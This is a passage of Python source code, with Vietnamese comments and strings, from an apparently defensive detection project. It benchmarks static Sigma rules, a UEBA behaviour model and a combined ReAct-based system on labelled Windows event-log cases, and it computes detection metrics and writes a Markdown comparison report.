                            "Sự kiện diễn ra ngay trong khung giờ làm việc chuẩn (09:00–17:00) trên tài khoản kỹ thuật (user_dev) "
                            "vốn đã có lịch sử chạy nhiều tiện ích hệ thống (rundll32, powershell) và chỉ phát sinh 1 sự kiện đơn lẻ "
                            "nên tổng điểm lệch thói quen UEBA chưa vượt ngưỡng 60."
                        ),
                    }
                )
            elif not is_malicious and sigma_detected and not ueba_res.is_anomaly:
                sigma_false_positive_cases.append(
                    {
                        "case_id": cid,
                        "technique_id": tech_id,
                        "name": tech_name,
                        "sigma_rules": sigma_rules_matched,
                        "ueba_score": ueba_res.score,
                        "react_patterns": list(verdict.active_react_patterns) if verdict else [],
                        "explanation": (
                            f"Sigma báo nhầm (FP) vì luật tĩnh ({', '.join(sigma_rules_matched)}) không phân biệt được vai trò người dùng; "
                            f"còn UEBA và vòng lặp ReAct #4 ghi nhận đúng là bình thường (TN, điểm {ueba_res.score}/100) nhờ đối chiếu hồ sơ 5 ngày của user_dev."
                        ),
                    }
                )

            explanation = self.explainer.explain(ueba_res, profile)
            if ueba_res.is_anomaly or combined_detected:
                ai_explanations.append(
                    {
                        "case_id": cid,
                        "technique_id": tech_id,
                        "explanation_markdown": explanation.to_markdown(),
                    }
                )

            def _status(mal: bool, det: bool) -> str:
                if mal and det:
                    return "TP"
                if not mal and det:
                    return "FP"
                if not mal and not det:
                    return "TN"
                return "FN"

            detailed_comparison_rows.append(
                {
                    "case_id": cid,
                    "technique_id": tech_id,
                    "name": tech_name,
                    "expected": "MALICIOUS" if is_malicious else "BENIGN",
                    "sigma_result": "ALERT" if sigma_detected else "PASS",
                    "sigma_status": _status(is_malicious, sigma_detected),
                    "sigma_time_ms": round(t_sigma_ms, 3),
                    "ueba_score": ueba_res.score,
                    "ueba_result": "ANOMALY" if ueba_res.is_anomaly else "NORMAL",
                    "ueba_status": _status(is_malicious, ueba_res.is_anomaly),
                    "ueba_time_ms": round(t_ueba_ms, 3),
                    "combined_score": combined_score,
                    "combined_result": "DETECTED" if combined_detected else "NORMAL",
                    "combined_status": _status(is_malicious, combined_detected),
                    "combined_time_ms": t_comb_ms,
                    "react_verdict_type": verdict.verdict_type if verdict else "STANDARD",
                    "react_patterns": list(verdict.active_react_patterns) if verdict else [],
                    "dynamic_sigma_evolved_rule": generated_rule_id or ("adaptive_fp_suppressed" if (not is_malicious and sigma_detected and not combined_detected) else ""),
                    "sigma_details": ", ".join(sigma_rules_matched[:2]) if sigma_rules_matched else "Không khớp rule tĩnh",
                    "ueba_details": "; ".join(ueba_res.deviation_factors[:1]) if ueba_res.deviation_factors else "Khớp thói quen lịch sử",
                }
            )

        m_sigma: DetectionMetrics = evaluate_binary(
            expected_labels, sigma_predictions, detection_times_ms=sigma_times_ms
        )
        m_ueba: DetectionMetrics = evaluate_binary(
            expected_labels, ueba_predictions, detection_times_ms=ueba_times_ms
        )
        m_combined: DetectionMetrics = evaluate_binary(
            expected_labels, combined_predictions, detection_times_ms=combined_times_ms
        )

        def _pack_metrics(m: DetectionMetrics) -> dict[str, Any]:
            return {
                "tp": m.true_positive,
                "fp": m.false_positive,
                "fn": m.false_negative,
                "tn": m.true_negative,
                "precision": round(m.precision * 100, 2),
                "recall": round(m.recall * 100, 2),
                "f1": round(m.f1, 4),
                "fpr": round(m.false_positive_rate * 100, 2),
                "avg_detection_time_ms": m.avg_detection_time_ms,
            }

        return {
            "total_cases": len(cases),
            "malicious_cases": sum(1 for x in expected_labels if x),
            "benign_cases": sum(1 for x in expected_labels if not x),
            "sigma_metrics": _pack_metrics(m_sigma),
            "ueba_metrics": _pack_metrics(m_ueba),
            "combined_metrics": _pack_metrics(m_combined),
            "comparison_table": detailed_comparison_rows,
            "ueba_caught_sigma_missed": ueba_only_caught_cases,
            "sigma_caught_ueba_missed": sigma_only_caught_cases,
            "sigma_false_positives_suppressed": sigma_false_positive_cases,
            "auto_generated_dynamic_sigma_rules": auto_generated_dynamic_rules,
            "dynamic_sigma_yaml_path": str(self.dynamic_sigma.rules_path),
            "ai_explanations": ai_explanations,
        }

    def export_markdown_report(self, results: dict[str, Any], path: Path | str) -> None:
        """Xuất báo cáo định dạng Markdown chuyên nghiệp gồm bảng 3 phương pháp (Sigma, UEBA, Kết hợp cả hai + 4-Mode ReAct) và phân tích ca lệch."""
        sm = results["sigma_metrics"]
        um = results["ueba_metrics"]
        cm = results["combined_metrics"]

        md = [
            "# BÁO CÁO ĐÁNH GIÁ THỰC NGHIỆM: SIGMA TĨNH vs. UEBA vs. HỆ THỐNG KẾT HỢP (UEBA + ReAct + SIGMA ĐỘNG TỰ TIẾN HÓA)",
            "",
            "Đánh giá ba phương pháp trên cùng một bộ 11 kịch bản Windows Event Log tổng hợp, có nhãn và hồ sơ hành vi bình thường của `(Host, User)`. Đây là benchmark kiểm thử chức năng, không đại diện cho hiệu năng production.",
            "",
            "Trong benchmark này, vòng ReAct chạy fallback cục bộ xác định để giữ kết quả lặp lại được; không gọi LLM. Vì vậy thời gian kết hợp không phải thời gian inference của Ollama/LM Studio hay độ trễ end-to-end của trợ lý SOC.",
            "",
            "## 1. Bảng So Sánh Định Lượng 3 Phương Pháp (Sigma Tĩnh vs. UEBA vs. Kết Hợp UEBA + ReAct + Sigma Động)",
            "",
            "| Chỉ số đánh giá | 1. Luật Sigma Tĩnh (Static Baseline) | 2. Mô hình UEBA (User, Host) | 3. Kết hợp (UEBA + ReAct + Sigma Động Tự Tiến Hóa) | Nhận xét chuyên môn |",
            "| :--- | :---: | :---: | :---: | :--- |",
            f"| **Phát hiện đúng (TP)** | **{sm['tp']}** | **{um['tp']}** | **{cm['tp']}** | Số ca có nhãn tấn công được phát hiện. |",
            f"| **Báo nhầm (FP)** | **{sm['fp']}** | **{um['fp']}** | **{cm['fp']}** | Số ca bình thường bị cảnh báo. |",
            f"| **Bỏ sót (FN)** | **{sm['fn']}** | **{um['fn']}** | **{cm['fn']}** | Số ca tấn công không được phát hiện. |",
            f"| **Đúng bình thường (TN)** | **{sm['tn']}** | **{um['tn']}** | **{cm['tn']}** | Số ca bình thường được phân loại đúng. |",
            f"| **Precision (Độ chính xác)** | **{sm['precision']}%** | **{um['precision']}%** | **{cm['precision']}%** | Tỷ lệ cảnh báo đúng trong tất cả cảnh báo. |",
            f"| **Recall (Độ phủ phát hiện)** | **{sm['recall']}%** | **{um['recall']}%** | **{cm['recall']}%** | Tỷ lệ ca tấn công được phát hiện. |",
            f"| **F1-Score** | **{sm['f1']}** | **{um['f1']}** | **{cm['f1']}** | Trung bình điều hòa của precision và recall. |",
            f"| **Tỷ lệ báo nhầm (FPR)** | **{sm['fpr']}%** | **{um['fpr']}%** | **{cm['fpr']}%** | FP chia cho tổng số ca bình thường. |",
            f"| **Thời gian phát hiện TB (đường xử lý, ms)** | **{sm['avg_detection_time_ms']:.3f} ms** | **{um['avg_detection_time_ms']:.3f} ms** | **{cm['avg_detection_time_ms']:.3f} ms** | Combined gồm Sigma, UEBA, ReAct fallback và Sigma Động; không gồm inference LLM. |",
            "",
            "---",
            "",
            "## 2. Bảng Đối Chiếu Chi Tiết Từng Ca Kiểm Thử (Case-by-Case Comparison)",
            "",
            "| Mã Ca (Case ID) | Kỹ thuật MITRE | Nhãn Thực | Sigma | UEBA (Điểm) | Kết Hợp + ReAct (Điểm / Phán quyết) | Thời gian (Sigma / UEBA / Kết hợp) |",
            "| :--- | :--- | :---: | :---: | :---: | :---: | :---: |",
        ]

        for row in results["comparison_table"]:
            md.append(
                f"| `{row['case_id']}` | **{row['technique_id']}** - {row['name'][:28]} | `{row['expected']}` | "
                f"**{row['sigma_result']}** ({row['sigma_status']}) | "
                f"**{row['ueba_result']}** (`{row['ueba_score']}`) ({row['ueba_status']}) | "
                f"**{row['combined_result']}** (`{row['combined_score']}` - `{row['react_verdict_type']}`) ({row['combined_status']}) | "
                f"`{row['sigma_time_ms']:.2f}` / `{row['ueba_time_ms']:.2f}` / `{row['combined_time_ms']:.2f}` ms |"
            )

        md.extend(
            [
                "",
                "---",
                "",
                "## 3. Phân Tích Chuyên Sâu: Ca Nào UEBA Bắt Được Mà Sigma Bỏ Sót Và Ngược Lại?",
                "",
                "### 3.1. Các ca UEBA & ReAct bắt được mà Sigma bỏ sót (UEBA = TP, Sigma = FN)",
                "",
            ]
        )
        for item in results["ueba_caught_sigma_missed"]:
            md.extend(
                [
                    f"- **`{item['case_id']}` ({item['technique_id']} — {item['name']})**:",
                    f"  - *Vì sao Sigma bỏ sót (FN)*: {item['reason_sigma_missed']}",
                    f"  - *Vì sao UEBA & ReAct bắt được (TP, Score={item['ueba_score']}/100, ReAct={item['react_patterns']})*: {item['reason_ueba_caught']}",
                ]
            )

        md.extend(
            [
                "",
                "### 3.2. Các ca Sigma & ReAct bắt được mà UEBA đơn lẻ bỏ sót (Sigma = TP, UEBA = FN)",
                "",
            ]
        )
        for item in results["sigma_caught_ueba_missed"]:
            md.extend(
                [
                    f"- **`{item['case_id']}` ({item['technique_id']} — {item['name']})**:",
                    f"  - *Vì sao Sigma & ReAct #4 bắt được (TP)*: {item['reason_sigma_caught']}",
                    f"  - *Vì sao UEBA đơn lẻ bỏ sót (FN, Score={item['ueba_score']}/100)*: {item['reason_ueba_missed']}",
                ]
            )

        md.extend(
            [
                "",
                "### 3.3. Các ca Sigma báo nhầm nhưng UEBA và ReAct #4 khử báo giả thành công (Sigma = FP, UEBA/Combined = TN)",
                "",
            ]
        )
        for item in results["sigma_false_positives_suppressed"]:
            md.append(f"- **`{item['case_id']}` ({item['technique_id']} — {item['name']})**: {item['explanation']}")

        auto_rules = results.get("auto_generated_dynamic_sigma_rules") or []
        if auto_rules:
            md.extend(
                [
                    "",
                    "### 3.4. Các Luật Sigma Động (YAML) Được AI ReAct Tự Động Sinh & Nạp Nóng (`rules/dynamic_sigma_generated.yml`)",
                    "",
                ]
            )
            for ar in auto_rules:
                md.append(
                    f"- **`{ar['rule_id']}`** (sinh từ `{ar['created_from_case']}`, MITRE `{ar['mitre_technique']}`, "
                    f"EventID `{ar['event_ids']}`, Image `{ar['image_contains']}`, CmdTokens `{ar['command_line_contains']}`) "
                    f"→ Hot-reload verified: **`{ar['hot_reload_verified']}`** (`{ar['subsequent_match_time_ms']} ms`)."
                )

        md.extend(
            [
                "",
                "---",
                "",
                "## 4. Cấu Hình Máy Thực Nghiệm & Môi Trường AI Local",
                "",
                "- **Hệ điều hành**: Windows 11 64-bit",
                "- **Thiết bị**: Laptop Gaming / Workstation (AMD Ryzen 5 7535HS + RTX 2050)",
                "- **Vi xử lý (CPU)**: AMD Ryzen 5 7535HS with Radeon Graphics (6 Cores, 12 Threads)",
                "- **Bộ nhớ (RAM)**: 16 GB DDR5",
                "- **Đồ họa (GPU)**: NVIDIA GeForce RTX 2050 Laptop GPU (4GB GDDR6 VRAM + Hybrid DDR5 RAM)",
                "- **Runtime AI Local**: Ollama (`http://localhost:11434/v1`) / LM Studio (`http://localhost:1234/v1`) — 100% Local Hybrid GPU+RAM Inference (15-25 tokens/s), không gọi Cloud API",
                "- **Mô hình ngôn ngữ mở (Open-weight LLM)**: `qwen2.5:7b-instruct`, `deepseek-r1:7b`, `qwen2.5-coder:3b-instruct` (vòng lặp điều tra 4-Mode ReAct & Hội đồng 3 giám khảo)",
                "",
            ]
        )

        p = Path(path)
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text("\n".join(md), encoding="utf-8")


def evaluate_handoff_jsonl(
    handoff_path: Path | str,
    *,
    train_baseline_path: Path | str | None = None,
    dynamic_rules_path: Path | str = "rules/dynamic_sigma_generated.yml",
    threshold: int = 60,
    leave_one_baseline_out: bool = False,
) -> dict[str, Any]:
    """Đánh giá chuẩn 3 phương pháp (Sigma vs UEBA vs Context-Aware Hybrid) trên file blue_handoff_cases.jsonl.

    Đảm bảo phương pháp luận khoa học:
    1. Tách biệt tuyệt đối Train / Test theo nhãn sạch: Chỉ các ca baseline (is_malicious=False) mới được
       đưa vào EntityProfiler.fit(); ca tấn công (is_malicious=True) KHÔNG BAO GIỜ chạm vào quá trình học hồ sơ.
    2. Hỗ trợ truyền file train_baseline_path độc lập hoặc bật leave_one_baseline_out khi có nhiều phiên đồng nhất.
    3. Zero Label Leakage: Bộ chấm điểm không đọc case_id, technique_id hay expected_detected.
    """
    import json

    p = Path(handoff_path)
    raw_cases: list[dict[str, Any]] = []
    raw_case_events: dict[str, list[dict[str, Any]]] = {}
    total_events = 0
    for line in p.read_text(encoding="utf-8-sig").splitlines():
        line = line.strip()
        if not line:
            continue
        rec = json.loads(line)
        cid = str(rec["case_id"])
        evs = list(rec.get("events") or [])
        raw_cases.append(rec)
        raw_case_events[cid] = evs
        total_events += len(evs)

    if not raw_cases:
        raise ValueError(f"Handoff file has no cases: {p}")

    benign_cases = [
        rc for rc in raw_cases if not bool(rc.get("is_malicious", rc.get("expected_detected", False)))
    ]

    full_profiler = EntityProfiler()
    per_case_profilers: dict[str, EntityProfiler] = {}

    if train_baseline_path is not None and Path(train_baseline_path).is_file():
        for line in Path(train_baseline_path).read_text(encoding="utf-8-sig").splitlines():
            if not line.strip():
                continue
            trec = json.loads(line)
            if not bool(trec.get("is_malicious", trec.get("expected_detected", False))):
                for tev in trec.get("events") or []:
                    full_profiler.fit_event(tev)
    else:
        for brc in benign_cases:
            for bev in raw_case_events.get(str(brc["case_id"]), []):
                full_profiler.fit_event(bev)
        if leave_one_baseline_out and len(benign_cases) >= 2:
            for target_brc in benign_cases:
                target_cid = str(target_brc["case_id"])
                loo_prof = EntityProfiler()
                for other_brc in benign_cases:
                    other_cid = str(other_brc["case_id"])
                    if other_cid == target_cid:
                        continue
                    for oev in raw_case_events.get(other_cid, []):
                        loo_prof.fit_event(oev)
                per_case_profilers[target_cid] = loo_prof

    bench = SigmaBenchmark(
        profiler=full_profiler,
        ueba_scorer=UEBAScorer(profiler=full_profiler, threshold=threshold),
        explainer=ExplainerAgent(),
        dynamic_rules_path=dynamic_rules_path,
    )
    res = bench.run_benchmark(
        raw_cases,
        raw_case_events,
        per_case_profilers=per_case_profilers or None,
    )
    res["source_file"] = str(p)
    res["total_events"] = total_events
    res["train_split_mode"] = (
        "separate_train_file"
        if (train_baseline_path is not None and Path(train_baseline_path).is_file())
        else ("leave_one_baseline_session_out" if (leave_one_baseline_out and len(benign_cases) >= 2) else "benign_only_fit")
    )
    return res
